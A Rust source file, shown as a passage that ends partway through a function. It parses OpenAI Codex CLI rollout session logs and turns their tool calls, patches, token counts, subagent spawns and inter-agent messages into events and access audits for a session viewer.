//! OpenAI Codex CLI source adapter.
//!
//! Codex writes one "rollout" file per thread under
//! `$CODEX_HOME/sessions/YYYY/MM/DD/rollout-<time>-<thread id>.jsonl`
//! (`CODEX_HOME` defaults to `~/.codex`). Files that have been idle for a week
//! are compressed in place to `.jsonl.zst`. Two line formats exist:
//!
//! - **Legacy** (Codex CLI 0.2x/0.3x, 2025): the first line is
//!   `{id, timestamp, instructions, git}` and every later line is a bare
//!   response item (`message`, `function_call`, ...) or `{record_type}`. Lines
//!   carry no timestamp and there is no token usage.
//! - **Envelope** (later releases): every line is
//!   `{timestamp, type, payload}`. `session_meta` opens the file, model output
//!   arrives as `response_item`, and `event_msg` holds user messages, token
//!   counts, turn ends and (in "paginated" history) completed tool items.
//!
//! A subagent is a thread of its own with its own rollout file; its
//! `session_meta` names the parent thread. The format is not a published
//! contract, so parsing is tolerant: unknown lines and fields are skipped.

use crate::claude::SessionInfo;
use crate::event::{tidy_command, tidy_path, Access, Audit, Event, Kind, Source, Tokens, ROOT};
use crate::util::{clean, one_line, parse_ts, str_hash64};
use serde_json::Value;
use std::collections::{HashMap, HashSet};
use std::fs::{self, File};
use std::io::{BufReader, Read, Seek, SeekFrom};
use std::path::{Path, PathBuf};

/// Label shown in the session list.
pub const TOOL: &str = "codex";

/// Polls between scans for new subagent files (the app polls 4 times a second).
const SCAN_EVERY: u32 = 8;

/// Codex's agent path for the top-level agent.
const ROOT_PATH: &str = "/root";

pub struct CodexSource {
    root: Agent,
    children: Vec<Agent>,
    /// `sessions` directory and the `YYYY/MM/DD` of the root file, when the
    /// root lives in the usual tree. Subagent files are only looked for there.
    tree: Option<(PathBuf, String)>,
    /// Rollout files already read for subagent metadata.
    examined: HashMap<PathBuf, Option<Meta>>,
    /// Thread id -> agent id.
    threads: HashMap<String, String>,
    /// Codex agent path (`/root/worker`) -> agent id.
    paths: HashMap<String, String>,
    spawns: Vec<Event>,
    messages: HashSet<u64>,
    polls: u32,
    /// Set by [`Source::poll_to_end`]; passed to every file reader.
    to_end: bool,
}

impl CodexSource {
    pub fn open(path: &Path) -> Self {
        let tree = path.parent().and_then(|day| {
            let parts: Vec<&std::ffi::OsStr> = day.iter().collect();
            let n = parts.len();
            (n >= 4 && parts[n - 4] == std::ffi::OsStr::new("sessions")).then(|| {
                let date = parts[n - 3..]
                    .iter()
                    .map(|p| p.to_string_lossy())
                    .collect::<Vec<_>>()
                    .join("/");
                (day.ancestors().nth(3).unwrap_or(day).to_path_buf(), date)
            })
        });
        let mut paths = HashMap::new();
        paths.insert(ROOT_PATH.to_string(), ROOT.to_string());
        Self {
            root: Agent::new(path.to_path_buf(), ROOT.to_string()),
            children: Vec::new(),
            tree,
            examined: HashMap::new(),
            threads: HashMap::new(),
            paths,
            spawns: Vec::new(),
            messages: HashSet::new(),
            polls: 0,
            to_end: false,
        }
    }

    /// Looks for rollout files of threads spawned by this session's agents.
    fn scan(&mut self) {
        let (Some((dir, from)), Some(root_id)) = (&self.tree, &self.root.st.thread_id) else {
            return;
        };
        self.threads
            .entry(root_id.clone())
            .or_insert_with(|| ROOT.to_string());
        for path in rollout_files(dir, from) {
            if path == self.root.lines.path || self.examined.contains_key(&path) {
                continue;
            }
            // A file whose first line is not complete yet is tried again later.
            if let Some(line) = first_line(&path) {
                let meta = parse_meta(&line).filter(|m| m.parent.is_some());
                self.examined.insert(path, meta);
            }
        }
        // Attach children whose parent is known, until nothing changes, so a
        // grandchild found before its parent still gets attached.
        loop {
            let ready: Vec<(PathBuf, Meta, String)> = self
                .examined
                .iter()
                .filter_map(|(path, meta)| {
                    let m = meta.as_ref()?;
                    let parent = self.threads.get(m.parent.as_deref()?)?;
                    (!self.threads.contains_key(&m.thread_id))
                        .then(|| (path.clone(), m.clone(), parent.clone()))
                })
                .collect();
            if ready.is_empty() {
                break;
            }
            for (path, m, parent) in ready {
                let id = m.thread_id.clone();
                self.threads.insert(id.clone(), id.clone());
                if !m.agent_path.is_empty() {
                    self.paths.insert(m.agent_path.clone(), id.clone());
                }
                let label = if m.nickname.is_empty() {
                    m.agent_path.clone()
                } else {
                    m.nickname.clone()
                };
                self.spawns.push(Event {
                    ts: m.ts.unwrap_or(self.root.st.last_ts),
                    kind: Kind::Spawn {
                        id: id.clone(),
                        parent,
                        agent_type: if m.role.is_empty() {
                            "agent".into()
                        } else {
                            m.role
                        },
                        label,
                    },
                });
                let mut child = Agent::new(path, id);
                child.lines.to_end = self.to_end;
                self.children.push(child);
            }
        }
    }
}

impl Source for CodexSource {
    fn poll(&mut self) -> Vec<Event> {
        let mut out = Vec::new();
        let mut ctx = Ctx {
            paths: &self.paths,
            messages: &mut self.messages,
        };
        self.root.read(&mut ctx, &mut out);
        if self.polls.is_multiple_of(SCAN_EVERY) {
            self.scan();
        }
        self.polls = self.polls.wrapping_add(1);
        let mut ctx = Ctx {
            paths: &self.paths,
            messages: &mut self.messages,
        };
        for child in &mut self.children {
            child.read(&mut ctx, &mut out);
        }
        let mut events = std::mem::take(&mut self.spawns);
        events.append(&mut out);
        events.sort_by_key(|e| e.ts); // stable: a spawn stays ahead of same-time events
        events
    }

    fn poll_to_end(&mut self) -> Vec<Event> {
        self.set_to_end(true);
        let events = self.poll();
        // Back to tailing: a later `poll` holds a half-written line back.
        self.set_to_end(false);
        events
    }
}

impl CodexSource {
    fn set_to_end(&mut self, on: bool) {
        self.to_end = on;
        self.root.lines.to_end = on;
        for child in &mut self.children {
            child.lines.to_end = on;
        }
    }
}

/// What every file of a session shares while lines are parsed.
struct Ctx<'a> {
    paths: &'a HashMap<String, String>,
    /// Inter-agent messages already emitted; one may be written in the
    /// sender's and in the recipient's file.
    messages: &'a mut HashSet<u64>,
}

struct Agent {
    lines: Lines,
    st: State,
}

impl Agent {
    fn new(path: PathBuf, id: String) -> Self {
        Self {
            lines: Lines::new(path),
            st: State::new(id),
        }
    }

    fn read(&mut self, ctx: &mut Ctx, out: &mut Vec<Event>) {
        let st = &mut self.st;
        self.lines.read(|line| st.parse(line, ctx, out));
    }
}

// ---------------------------------------------------------------- reading

/// Incremental line reader. Plain files are tailed from a byte offset and an
/// incomplete last line is held back; compressed files are cold (Codex only
/// compresses idle sessions), so they are decoded once.
struct Lines {
    path: PathBuf,
    offset: u64,
    carry: Vec<u8>,
    done: bool,
    /// Treat a last line without a newline as complete. See
    /// [`Source::poll_to_end`].
    to_end: bool,
}

impl Lines {
    fn new(path: PathBuf) -> Self {
        Self {
            path,
            offset: 0,
            carry: Vec::new(),
            done: false,
            to_end: false,
        }
    }

    fn read(&mut self, mut each: impl FnMut(&str)) {
        if is_compressed(&self.path) {
            if !self.done {
                self.done = true;
                let buf = decompress(&self.path);
                for line in buf.split(|&b| b == b'\n') {
                    if let Ok(line) = std::str::from_utf8(line) {
                        each(line);
                    }
                }
            }
            return;
        }
        let Ok(mut file) = File::open(&self.path) else {
            return;
        };
        let len = file.metadata().map(|m| m.len()).unwrap_or(0);
        if len < self.offset {
            self.offset = 0;
            self.carry.clear();
        }
        if len == self.offset || file.seek(SeekFrom::Start(self.offset)).is_err() {
            return;
        }
        let mut buf = std::mem::take(&mut self.carry);
        let Ok(n) = file.read_to_end(&mut buf) else {
            self.carry = buf;
            return;
        };
        self.offset += n as u64;
        let mut start = 0;
        while let Some(pos) = buf[start..].iter().position(|&b| b == b'\n') {
            if let Ok(line) = std::str::from_utf8(&buf[start..start + pos]) {
                each(line);
            }
            start += pos + 1;
        }
        buf.drain(..start);
        if self.to_end && !buf.is_empty() {
            // One-shot read of a complete file: the last line is whole.
            if let Ok(line) = std::str::from_utf8(&buf) {
                each(line);
            }
            buf.clear();
        }
        self.carry = buf; // incomplete last line, finished on a later poll
    }
}

fn is_compressed(path: &Path) -> bool {
    path.extension().and_then(|e| e.to_str()) == Some("zst")
}

/// Decodes every zstd frame of a file. A corrupt or truncated file yields
/// what could be decoded before the damage.
fn decompress(path: &Path) -> Vec<u8> {
    let mut out = Vec::new();
    let Ok(file) = File::open(path) else {
        return out;
    };
    let mut src = BufReader::new(file);
    while let Ok(mut dec) = ruzstd::decoding::StreamingDecoder::new(&mut src) {
        if dec.read_to_end(&mut out).is_err() {
            break;
        }
    }
    out
}

/// The first complete line of a rollout file, read without loading the rest.
fn first_line(path: &Path) -> Option<String> {
    const MAX: usize = 4 << 20; // session_meta embeds the base instructions
    let file = File::open(path).ok()?;
    let mut src: Box<dyn Read> = if is_compressed(path) {
        Box::new(ruzstd::decoding::StreamingDecoder::new(BufReader::new(file)).ok()?)
    } else {
        Box::new(file)
    };
    let mut buf = Vec::new();
    let mut chunk = [0u8; 16 * 1024];
    loop {
        let n = src.read(&mut chunk).ok()?;
        if n == 0 {
            return None;
        }
        let had = buf.len();
        buf.extend_from_slice(&chunk[..n]);
        if let Some(pos) = buf[had..].iter().position(|&b| b == b'\n') {
            buf.truncate(had + pos);
            return String::from_utf8(buf).ok();
        }
        if buf.len() > MAX {
            return None;
        }
    }
}

// ---------------------------------------------------------------- parsing

/// Per-file parse state.
struct State {
    agent: String,
    thread_id: Option<String>,
    last_ts: i64,
    model: String,
    /// Last cumulative token count, to turn running totals into increments.
    total: Option<Raw>,
    /// Ids of calls already shown as a `Tool`.
    shown: HashSet<String>,
    /// Code-mode `exec` calls waiting for their output. Such a call runs a
    /// script; the commands, patches and MCP calls it makes arrive as
    /// completed items and are shown instead. An `exec` with no such item is
    /// shown when its output arrives.
    execs: HashMap<String, Pending>,
    /// The latest `exec` call still running: completed items belong to it.
    open_exec: Option<String>,
    /// Working directory the session first named, and the home directory:
    /// audit paths are shown relative to them.
    cwd: String,
    home: String,
}

struct Pending {
    ts: i64,
    detail: String,
    key: u64,
    effects: bool,
}

/// Token counts as Codex reports them: `input` includes `cached`.
#[derive(Clone, Copy, Default, PartialEq)]
struct Raw {
    input: u64,
    cached: u64,
    output: u64,
}

impl Raw {
    fn from(v: &Value) -> Option<Raw> {
        v.as_object()?;
        let n = |k: &str| v[k].as_u64().unwrap_or(0);
        Some(Raw {
            input: n("input_tokens"),
            cached: n("cached_input_tokens"),
            output: n("output_tokens"),
        })
    }

    /// `self - prev`, or `None` when any count went down (a reset).
    fn since(&self, prev: &Raw) -> Option<Raw> {
        Some(Raw {
            input: self.input.checked_sub(prev.input)?,
            cached: self.cached.checked_sub(prev.cached)?,
            output: self.output.checked_sub(prev.output)?,
        })
    }

    /// Codex counts cached tokens inside `input_tokens` (as the OpenAI API
    /// does), and reasoning tokens inside `output_tokens`.
    fn tokens(&self) -> Tokens {
        Tokens {
            input: self.input.saturating_sub(self.cached),
            output: self.output,
            cache_read: self.cached.min(self.input),
            ..Tokens::default()
        }
    }
}

impl State {
    fn new(agent: String) -> Self {
        Self {
            agent,
            thread_id: None,
            last_ts: 0,
            model: String::new(),
            total: None,
            shown: HashSet::new(),
            execs: HashMap::new(),
            open_exec: None,
            cwd: String::new(),
            home: std::env::var("HOME").unwrap_or_default(),
        }
    }

    fn parse(&mut self, line: &str, ctx: &mut Ctx, out: &mut Vec<Event>) {
        let Ok(v) = serde_json::from_str::<Value>(line) else {
            return;
        };
        if !v.is_object() {
            return;
        }
        if let (Some(kind), true) = (v["type"].as_str(), v["payload"].is_object()) {
            // Envelope format.
            if let Some(ts) = v["timestamp"].as_str().and_then(parse_ts) {
                self.last_ts = ts;
            }
            let p = &v["payload"];
            // The first one only: paths relative to a directory that changes
            // mid-session could name two files with the same text.
            if let ("session_meta" | "turn_context", Some(cwd), true) =
                (kind, p["cwd"].as_str(), self.cwd.is_empty())
            {
                self.cwd = cwd.to_string();
            }
            match kind {
                "session_meta" => {
                    if let Some(id) = p["id"].as_str() {
                        self.thread_id.get_or_insert_with(|| id.to_string());
                    }
                }
                "turn_context" => {
                    if let Some(m) = p["model"].as_str() {
                        self.model = m.to_string();
                    }
                }
                "response_item" => self.item(p, true, ctx, out),
                "event_msg" => self.event(p, out),
                "inter_agent_communication" => self.message(p, ctx, out),
                _ => {}
            }
        } else if v["type"].is_string() {
            // Legacy format: a bare response item, with no time of its own.
            self.item(&v, false, ctx, out);
        } else if let (Some(id), Some(ts)) =
            (v["id"].as_str(), v["timestamp"].as_str().and_then(parse_ts))
        {
            // Legacy session header.
            self.thread_id.get_or_insert_with(|| id.to_string());
            self.last_ts = ts;
        }
    }

    fn push(&self, out: &mut Vec<Event>, kind: Kind) {
        out.push(Event {
            ts: self.last_ts,
            kind,
        });
    }

    fn tool(
        &self,
        out: &mut Vec<Event>,
        ts: i64,
        tool: String,
        detail: &str,
        key: u64,
        audit: Audit,
    ) {
        out.push(Event {
            ts,
            kind: Kind::Tool {
                agent: self.agent.clone(),
                tool,
                detail: clean(detail, 80),
                key,
                audit,
            },
        });
    }

    /// A path as the audit trail shows it. See [`tidy_path`].
    fn path(&self, path: &str) -> String {
        tidy_path(path.trim(), &self.cwd, &self.home)
    }

    /// Audit of a shell call. A call that is exactly `apply_patch` (or
    /// `applypatch`) and its patch (see [`sole_patch`]) writes the files it
    /// names. Anything else runs its command line, with the home directory
    /// as `~`; when that command line also mentions a patch tool, the files
    /// its patch names count as written too, and the patch itself is cut out
    /// of the command (see [`cut_patches`]).
    fn shell_audit(&self, cmd: &[&str]) -> Audit {
        if let [tool, patch] = cmd {
            if PATCH_TOOLS.contains(tool) {
                return self.patch_audit(patch);
            }
        }
        let text = shell_text(cmd);
        if let Some(patch) = sole_patch(&text) {
            return self.patch_audit(patch);
        }
        if mentions_patch(&text) {
            let shown = tidy_command(&cut_patches(&text), &self.home);
            // The mark that commands may be missing must survive the cut
            // to the target length.
            let shown = match shown.strip_suffix(REST_NOT_SHOWN) {
                Some(head) => {
                    let room = Audit::TARGET_MAX - REST_NOT_SHOWN.chars().count();
                    format!("{}{REST_NOT_SHOWN}", one_line(head, room))
                }
                None => shown,
            };
            Audit::new(Access::Execute, [shown]).and(self.patch_audit(&text))
        } else {
            Audit::new(Access::Execute, [tidy_command(&text, &self.home)])
        }
    }

    fn patch_audit(&self, patch: &str) -> Audit {
        Audit::new(
            Access::Write,
            patch_targets(patch).into_iter().map(|p| self.path(p)),
        )
    }

    /// Audit of a function call, by its name and arguments. With
    /// [`State::item_audit`] and the call sites in [`State::item`], this is
    /// where Codex tool names become a tool-neutral [`Access`]; a name not
    /// handled is `Other`.
    fn call_audit(&self, name: &str, args: &Value) -> Audit {
        match name {
            "shell" | "container.exec" | "local_shell" | "shell_command" | "exec_command" => {
                // The first of the two that holds something: an empty
                // `command` does not hide a `cmd`.
                let empty = |v: &Value| match v {
                    Value::Null => true,
                    Value::String(s) => s.trim().is_empty(),
                    Value::Array(a) => a.is_empty(),
                    _ => false,
                };
                let cmd = [&args["command"], &args["cmd"]]
                    .into_iter()
                    .find(|v| !empty(v));
                match cmd {
                    Some(Value::String(s)) => self.shell_audit(&[s.as_str()]),
                    Some(v @ Value::Array(_)) => self.shell_audit(&strings(v)),
                    _ => Audit::default(),
                }
            }
            "apply_patch" | "applypatch" => match args["input"].as_str().or(args["patch"].as_str())
            {
                Some(p) => self.patch_audit(p),
                None => Audit::default(),
            },
            "view_image" => match args["path"].as_str() {
                Some(p) => Audit::new(Access::Read, [self.path(p)]),
                None => Audit::default(),
            },
            _ => Audit::default(),
        }
    }

    /// Audit of a completed item (see [`effect`] for the same items' names).
    fn item_audit(&self, ty: &str, it: &Value) -> Audit {
        let s = |k: &str| it[k].as_str().unwrap_or("");
        match ty {
            "CommandExecution" => {
                let parsed = it["parsed_cmd"]
                    .as_array()
                    .map(Vec::as_slice)
                    .unwrap_or(&[]);
                let kind = |c: &Value| c["type"].as_str().unwrap_or("").to_string();
                let reads = !parsed.is_empty()
                    && parsed
                        .iter()
                        .all(|c| matches!(kind(c).as_str(), "read" | "search" | "list_files"));
                if reads {
                    // A search or listing with no path covers the working
                    // directory.
                    let paths = parsed.iter().map(|c| {
                        let p = c["path"].as_str().or(c["name"].as_str());
                        p.map_or_else(|| ".".to_string(), |p| self.path(p))
                    });
                    Audit::new(Access::Read, paths)
                } else {
                    match &it["command"] {
                        Value::String(c) => self.shell_audit(&[c.as_str()]),
                        c => self.shell_audit(&strings(c)),
                    }
                }
            }
            "FileChange" => {
                // Each changed file, and where a renamed one went.
                let files = it["changes"].as_object().into_iter().flatten();
                let paths = files.flat_map(|(path, change)| {
                    let moved = [&change["move_path"], &change["update"]["move_path"]]
                        .into_iter()
                        .find_map(Value::as_str);
                    std::iter::once(path.as_str()).chain(moved)
                });
                Audit::new(Access::Write, paths.map(|p| self.path(p)))
            }
            "WebSearch" => Audit::search(s("query")),
            "Extension" if it["kind"] == "web.search" => Audit::search(s("query")),
            "ImageView" => Audit::new(Access::Read, [self.path(s("path"))]),
            _ => Audit::default(),
        }
    }

    fn error(&self, out: &mut Vec<Event>) {
        self.push(
            out,
            Kind::ToolError {
                agent: self.agent.clone(),
            },
        );
    }

    /// A model output item: a message, a tool call or a tool result.
    fn item(&mut self, p: &Value, envelope: bool, ctx: &mut Ctx, out: &mut Vec<Event>) {
        let call_id = p["call_id"].as_str().unwrap_or("").to_string();
        match p["type"].as_str().unwrap_or("") {
            "message" => {
                let role = p["role"].as_str().unwrap_or("");
                for block in p["content"].as_array().map(Vec::as_slice).unwrap_or(&[]) {
                    let text = block["text"].as_str().unwrap_or("").trim_start();
                    if text.is_empty() {
                        continue;
                    }
                    match (role, block["type"].as_str().unwrap_or("")) {
                        ("assistant", "output_text" | "text") => self.push(
                            out,
                            Kind::Text {
                                agent: self.agent.clone(),
                                text: clean(text, 400),
                            },
                        ),
                        // The envelope format records what the user typed as
                        // an event; its user items also hold injected context.
                        // Legacy files only have the item: skip the injected
                        // `<environment_context>` and `<user_instructions>`.
                        ("user", "input_text") if !envelope && !text.starts_with('<') => self.push(
                            out,
                            Kind::Prompt {
                                agent: self.agent.clone(),
                                text: clean(text, 400),
                            },
                        ),
                        _ => {}
                    }
                }
            }
            "function_call" => {
                let name = p["name"].as_str().unwrap_or("?");
                let raw = p["arguments"].as_str().unwrap_or("");
                let args: Value = serde_json::from_str(raw).unwrap_or(Value::Null);
                let full = match p["namespace"].as_str() {
                    Some(ns) if !ns.is_empty() => format!("{ns}.{name}"),
                    _ => name.to_string(),
                };
                let (tool, detail) = match (name, args["command"].as_array()) {
                    ("shell" | "container.exec", Some(_)) => shell_tool(&strings(&args["command"])),
                    _ => (full.clone(), first_string(&args)),
                };
                let input = if args.is_null() {
                    raw.to_string()
                } else {
                    args.to_string()
                };
                self.shown.insert(call_id);
                self.tool(
                    out,
                    self.last_ts,
                    tool,
                    &detail,
                    str_hash64(&[&full, &input]),
                    self.call_audit(name, &args),
                );
            }
            "custom_tool_call" => {
                let name = p["name"].as_str().unwrap_or("?");
                let input = p["input"].as_str().unwrap_or("");
                let key = str_hash64(&[name, input]);
                if name == "exec" {
                    let detail = input.lines().find(|l| !l.trim().is_empty()).unwrap_or("");
                    self.execs.insert(
                        call_id.clone(),
                        Pending {
                            ts: self.last_ts,
                            detail: detail.trim().to_string(),
                            key,
                            effects: false,
                        },
                    );
                    self.open_exec = Some(call_id);
                    return;
                }
                let (tool, detail, audit) = if name == "apply_patch" {
                    (
                        "apply_patch".to_string(),
                        patch_files(input),
                        self.patch_audit(input),
                    )
                } else if PATCH_TOOLS.contains(&name) {
                    // Another name for the patch tool: shown as before,
                    // audited as the patch it is.
                    (name.to_string(), clean(input, 80), self.patch_audit(input))
                } else {
                    (name.to_string(), clean(input, 80), Audit::default())
                };
                self.shown.insert(call_id);
                self.tool(out, self.last_ts, tool, &detail, key, audit);
            }
            "local_shell_call" => {
                let cmd = strings(&p["action"]["command"]);
                let (tool, detail) = shell_tool(&cmd);
                self.shown.insert(call_id);
                let key = str_hash64(&["shell", &p["action"]["command"].to_string()]);
                self.tool(
                    out,
                    self.last_ts,
                    tool,
                    &detail,
                    key,
                    self.shell_audit(&cmd),
                );
            }
            "web_search_call" => {
                let a = &p["action"];
                let q = a["query"]
                    .as_str()
                    .or(a["queries"][0].as_str())
                    .unwrap_or("");
                // Opening a page is a fetch of its URL; anything else is a
                // search.
                let audit = match a["url"].as_str() {
                    Some(url) => Audit::new(Access::Network, [url]),
                    None => Audit::search(q),
                };
                self.tool(
                    out,
                    self.last_ts,
                    "web_search".into(),
                    q,
                    str_hash64(&["web_search", &a.to_string()]),
                    audit,
                );
            }
            "function_call_output" | "custom_tool_call_output" => {
                let text = output_text(&p["output"]);
                if let Some(call) = self.execs.remove(&call_id) {
                    if self.open_exec.as_deref() == Some(call_id.as_str()) {
                        self.open_exec = None;
                    }
                    if !call.effects {
                        // A script that ran with no visible effect. Its
                        // source is not a command (its first line can be
                        // text the agent wrote), so the audit is `Other`.
                        let audit = Audit::default();
                        self.tool(out, call.ts, "exec".into(), &call.detail, call.key, audit);
                    }
                    if text.starts_with("Script failed") {
                        self.error(out);
                    }
                    return;
                }
                // Legacy shell output: `{"output": ..., "metadata": {"exit_code": N}}`.
                let failed = text.starts_with('{')
                    && serde_json::from_str::<Value>(&text)
                        .ok()
                        .and_then(|o| o["metadata"]["exit_code"].as_i64())
                        .is_some_and(|c| c != 0);
                if failed {
                    self.error(out);
                }
            }
            "agent_message" => self.message(p, ctx, out),
            _ => {}
        }
    }

    /// An `event_msg` payload.
    fn event(&mut self, p: &Value, out: &mut Vec<Event>) {
        match p["type"].as_str().unwrap_or("") {
            "user_message" => {
                let text = p["message"].as_str().unwrap_or("").trim();
                if !text.is_empty() {
                    self.push(
                        out,
                        Kind::Prompt {
                            agent: self.agent.clone(),
                            text: clean(text, 400),
                        },
                    );
                }
            }
            "item_completed" => self.completed(&p["item"], out),
            "token_count" => {
                let info = &p["info"];
                let Some(total) = Raw::from(&info["total_token_usage"]) else {
                    return;
                };
                // Totals are cumulative and the same count can be written
                // again (for a rate-limit update); emit only the increase.
                let new = match self.total {
                    None => Some(total),
                    Some(prev) => total.since(&prev),
                }
                .or_else(|| Raw::from(&info["last_token_usage"]))
                .unwrap_or_default();
                self.total = Some(total);
                let tokens = new.tokens();
                if !tokens.is_zero() {
                    self.push(
                        out,
                        Kind::Usage {
                            agent: self.agent.clone(),
                            tokens,
                            model: self.model.clone(),
                        },
                    );
                }
            }
            "task_complete" | "turn_aborted" if self.agent != ROOT => {
                let ok = p["type"] == "task_complete";
                self.push(
                    out,
                    Kind::Finish {
                        id: self.agent.clone(),
                        ok,
                        tokens: None,
                    },
                );
            }
            _ => {}
        }
    }

    /// A completed turn item (paginated history): the user's message, or the
    /// effect of a tool call.
    fn completed(&mut self, item: &Value, out: &mut Vec<Event>) {
        let ty = item["type"].as_str().unwrap_or("");
        if ty == "UserMessage" {
            let text: Vec<&str> = item["content"]
                .as_array()
                .map(Vec::as_slice)
                .unwrap_or(&[])
                .iter()
                .filter_map(|b| b["text"].as_str())
                .collect();
            let text = text.join(" ");
            if !text.trim().is_empty() {
                self.push(
                    out,
                    Kind::Prompt {
                        agent: self.agent.clone(),
                        text: clean(text.trim(), 400),
                    },
                );
            }
            return;
        }
        let Some((tool, detail, failed)) = effect(ty, item) else {
            return;
        };
        // An item for a call already shown (a direct MCP call) only adds
        // whether it failed.
        let id = item["id"].as_str().unwrap_or("");
        if id.is_empty() || !self.shown.contains(id) {
            if let Some(call) = self.open_exec.as_ref().and_then(|c| self.execs.get_mut(c)) {
                call.effects = true;
            }
            self.tool(
                out,
                self.last_ts,
                tool.clone(),
                &detail,
                item_key(&tool, item),
                self.item_audit(ty, item),
            );
        }
        if failed {
            self.error(out);
        }
    }

    /// A message between agents.
    fn message(&mut self, p: &Value, ctx: &mut Ctx, out: &mut Vec<Event>) {
        let resolve = |path: &str| ctx.paths.get(path).cloned();
        let from = p["author"]
            .as_str()
            .and_then(resolve)
            .unwrap_or_else(|| self.agent.clone());
        let Some(to) = p["recipient"].as_str().and_then(resolve) else {
            return;
        };
        let content = match &p["content"] {
            Value::String(s) => s.clone(),
            v => output_text(v),
        };
        if !ctx.messages.insert(str_hash64(&[&from, &to, &content])) {
            return;
        }
        self.push(
            out,
            Kind::Message {
                from,
                to,
                summary: clean(&content, 120),
            },
        );
    }
}

/// Tool name, display detail and failure of a completed item, or `None` for
/// items that are not tool activity (messages, reasoning, compaction).
fn effect(ty: &str, it: &Value) -> Option<(String, String, bool)> {
    let s = |k: &str| it[k].as_str().unwrap_or("").to_string();
    let status = it["status"].as_str().unwrap_or("");
    let mut failed = matches!(status, "failed" | "declined");
    let (tool, detail) = match ty {
        "CommandExecution" => {
            failed |= it["exit_code"].as_i64().is_some_and(|c| c != 0);
            let cmd = strings(&it["command"]);
            let parsed = it["parsed_cmd"]
                .as_array()
                .map(Vec::as_slice)
                .unwrap_or(&[]);
            let kind = parsed
                .first()
                .and_then(|c| c["type"].as_str())
                .unwrap_or("");
            let same = parsed.iter().all(|c| c["type"].as_str() == Some(kind));
            let c = parsed.first().unwrap_or(&Value::Null);
            match kind {
                "read" if same => (
                    "read".to_string(),
                    base(c["path"].as_str().or(c["name"].as_str()).unwrap_or("")),
                ),
                "search" if same => (
                    "search".to_string(),
                    c["query"].as_str().unwrap_or("").to_string(),
                ),
                "list_files" if same => (
                    "list_files".to_string(),
                    c["path"].as_str().map(base).unwrap_or_default(),
                ),
                _ => ("shell".to_string(), shell_text(&cmd)),
            }
        }
        "FileChange" => {
            let files: Vec<&str> = it["changes"]
                .as_object()
                .map(|m| m.keys().map(String::as_str).collect())
                .unwrap_or_default();
            ("apply_patch".to_string(), file_list(&files))
        }
        "McpToolCall" => {
            failed |= it["result"]["isError"].as_bool() == Some(true) || !it["error"].is_null();
            (
                format!("{}.{}", s("server"), s("tool")),
                first_string(&it["arguments"]),
            )
        }
        "DynamicToolCall" => {
            failed |= it["success"].as_bool() == Some(false);
            let name = match it["namespace"].as_str() {
                Some(ns) if !ns.is_empty() => format!("{ns}.{}", s("tool")),
                _ => s("tool"),
            };
            (name, first_string(&it["arguments"]))
        }
        "CollabAgentToolCall" => (s("tool"), s("prompt")),
        "WebSearch" => ("web_search".to_string(), s("query")),
        "ImageView" => ("view_image".to_string(), base(&s("path"))),
        "ImageGeneration" => ("image_gen".to_string(), String::new()),
        "Extension" => {
            failed |= !it["failure"].is_null();
            match it["kind"].as_str().unwrap_or("") {
                "web.search" => ("web_search".to_string(), s("query")),
                "image_gen.generation" => ("image_gen".to_string(), String::new()),
                "" => return None,
                k => (k.to_string(), String::new()),
            }
        }
        _ => return None,
    };
    Some((tool, detail, failed))
}

/// Repeat key of a completed item: the tool and the item without its id,
/// timing, status and results, so two runs of the same input match.
/// `Value`'s text form is canonical (serde_json keeps object keys sorted).
fn item_key(tool: &str, item: &Value) -> u64 {
    const VOLATILE: &[&str] = &[
        "id",
        "aggregated_output",
        "duration",
        "exit_code",
        "status",
        "process_id",
        "result",
        "error",
        "results",
        "stdout",
        "stderr",
        "success",
        "content_items",
        "agents_states",
        "receiver_thread_ids",
        "receiver_agents",
        "failure",
        "savedPath",
        "saved_path",
        "revisedPrompt",
        "revised_prompt",
        "generationId",
    ];
    let mut v = item.clone();
    if let Some(m) = v.as_object_mut() {
        for k in VOLATILE {
            m.remove(*k);
        }
    }
    str_hash64(&[tool, &v.to_string()])
}

/// The strings of a JSON array (a command's argv).
fn strings(v: &Value) -> Vec<&str> {
    v.as_array()
        .map(|a| a.iter().filter_map(Value::as_str).collect())
        .unwrap_or_default()
}

/// The command line a shell call runs: the script of `sh -lc <script>` when
/// the program is a known shell, and the whole argument list otherwise
/// (`python3 -c <code>` keeps its interpreter).
fn shell_text(cmd: &[&str]) -> String {
    match cmd {
        [shell, flag, script, ..] if is_shell(shell) && matches!(*flag, "-lc" | "-c") => {
            script.to_string()
        }
        _ => cmd.join(" "),
    }
}

/// Whether `program` (a name or a path) is a shell that runs `-c <script>`.
fn is_shell(program: &str) -> bool {
    let name = program.rsplit(['/', '\\']).next().unwrap_or(program);
    let name = name.strip_suffix(".exe").unwrap_or(name);
    matches!(
        name,
        "sh" | "bash" | "zsh" | "dash" | "ksh" | "mksh" | "ash" | "fish" | "pwsh"
    )
}

/// A shell call, or a patch applied through the shell (legacy files).
fn shell_tool(cmd: &[&str]) -> (String, String) {
    if let ["apply_patch", patch, ..] = cmd {
        return ("apply_patch".into(), patch_files(patch));
    }
    let text = shell_text(cmd);
    if text.trim_start().starts_with("apply_patch") {
        return ("apply_patch".into(), patch_files(&text));
    }
    ("shell".into(), text)
}

/// Files named in an `apply_patch` body.
fn patch_paths(patch: &str) -> Vec<&str> {
    patch
        .lines()
        .filter_map(|l| {
            ["*** Update File: ", "*** Add File: ", "*** Delete File: "]
                .iter()
                .find_map(|p| l.strip_prefix(p))
        })
        .collect()
}

/// The same files as a display detail.
fn patch_files(patch: &str) -> String {
    file_list(&patch_paths(patch))
}

/// Files an `apply_patch` body writes: those it names, and the new name of
/// each file it moves.
fn patch_targets(patch: &str) -> Vec<&str> {
    let mut files = patch_paths(patch);
    files.extend(
        patch
            .lines()
            .filter_map(|l| l.strip_prefix("*** Move to: ")),
    );
    files
}

/// The names a patch tool goes by in a shell script.
const PATCH_TOOLS: [&str; 2] = ["apply_patch", "applypatch"];

/// Whether a shell script mentions a patch tool, so its patches are cut out.
fn mentions_patch(script: &str) -> bool {
    PATCH_TOOLS.iter().any(|t| script.contains(t))
}

/// The patch of a shell script that is exactly `apply_patch` (or
/// `applypatch`) and its patch, with nothing before or after: a single-quoted
/// argument, or a heredoc with a quoted delimiter (`<<'EOF'`, `<<"EOF"`,
/// `<<\EOF`, `<<E'O'F`) with nothing else on its line, whose closing line
/// ends the script. Only a quoted delimiter makes the shell take the body as
/// it is: with a plain one it expands `$(...)` and joins a line ending in `\`
/// to the next, which can end the heredoc early. Anything else is `None`,
/// and the script is a command.
fn sole_patch(script: &str) -> Option<&str> {
    let script = script.trim();
